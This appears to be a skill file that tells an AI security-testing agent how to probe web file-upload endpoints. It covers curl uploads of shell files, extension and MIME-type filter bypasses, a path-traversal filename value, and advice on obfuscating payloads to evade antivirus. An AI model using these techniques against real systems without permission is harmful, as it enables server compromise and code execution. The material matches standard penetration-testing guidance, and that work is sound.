---
name: file-upload
description: Senior web application file upload security testing — multipart form data analysis, extension filtering bypasses (alternative extensions, double extensions, trailing dots/spaces), MIME-type spoofing, uploaded asset path discovery, and direct script execution verification.
metadata:
    origin: builtin
    source: persona/v0.1/skills/file-upload/SKILL.md
    tools: curl, python3
    triggers: file upload, upload, fileupload, avatar upload, dosya yükleme, multipart upload, extension bypass, upload filter
    version: 3.0.0
---
Assess HTTP file upload endpoints with senior red-team precision using an algorithmic 4-stage pipeline.
Never spray random extensions; systematically test server-side parser tolerances and execution permissions.

1. UPLOAD SURFACE & STORAGE RECONNAISSANCE:
   Inspect the upload form and response structure:
     curl -s -F "file=@test.txt;type=text/plain" "https://target/api/upload" -v
   Determine Storage Mechanics:
     - Direct web-root storage (e.g. /uploads/test.txt) -> direct execution possible.
     - Random UUID rename (e.g. /files/4f3a9e.bin) -> requires path disclosure or LFI to execute.
     - Cloud storage redirect (e.g. s3.amazonaws.com) -> isolate testing to bucket permissions.

2. EXTENSION PARSING & BLACKLIST BYPASS:
   When standard extensions (.php, .jsp, .aspx) return HTTP 400/403:
   Test alternative executable handlers:
     - PHP: .php3, .php4, .php5, .phtml, .pht, .phar, .inc
     - Java: .jspx, .jspf, .war
     - ASP.NET: .ashx, .asmx, .cer, .asa
   Test parser differentials:
     - Double extension: avatar.jpg.php (Apache mod_negotiation evaluates right-to-left)
     - Trailing characters: shell.php. or shell.php%20 (Windows filesystem strips trailing dots/spaces)
     - Case permutation: shell.pHp, shell.PhP
     - NTFS ADS (IIS): shell.php::$DATA

3. MIME-TYPE & CONTENT-TYPE HEADER MANIPULATION:
   Many naive filters inspect only the client-provided Content-Type header:
     curl -s -F "file=@shell.php;filename=shell.phtml;type=image/png" "https://target/api/upload"
   If the server accepts shell.phtml because Content-Type claims image/png, extension filtering is absent.

4. EXECUTION VERIFICATION & SITUATION HANDLING:
   - Canary Probe: Upload a benign verification file: `<?php echo 'CANARY_OK'; ?>`
   - Request the uploaded asset: `curl -s "https://target/uploads/shell.phtml"`
   - If output contains `CANARY_OK` without raw source code: execution confirmed.
   - Situation Handling:
     * 403 Forbidden on uploads directory: Execution may be disabled via Apache Options -ExecCGI
       or Nginx location block. Attempt path traversal in filename parameter:
       `filename=../shell.phtml` to drop the file outside the restricted directory.
     * 413 Payload Too Large: Chunk the payload or strip non-essential headers.
     * Anti-virus deletion: If file disappears immediately, EDR/AV signature matched payload.
       Encode payload using minimal obfuscation (string concatenation or base64 decoding).

## Sources

- https://portswigger.net/web-security/file-upload
- https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload
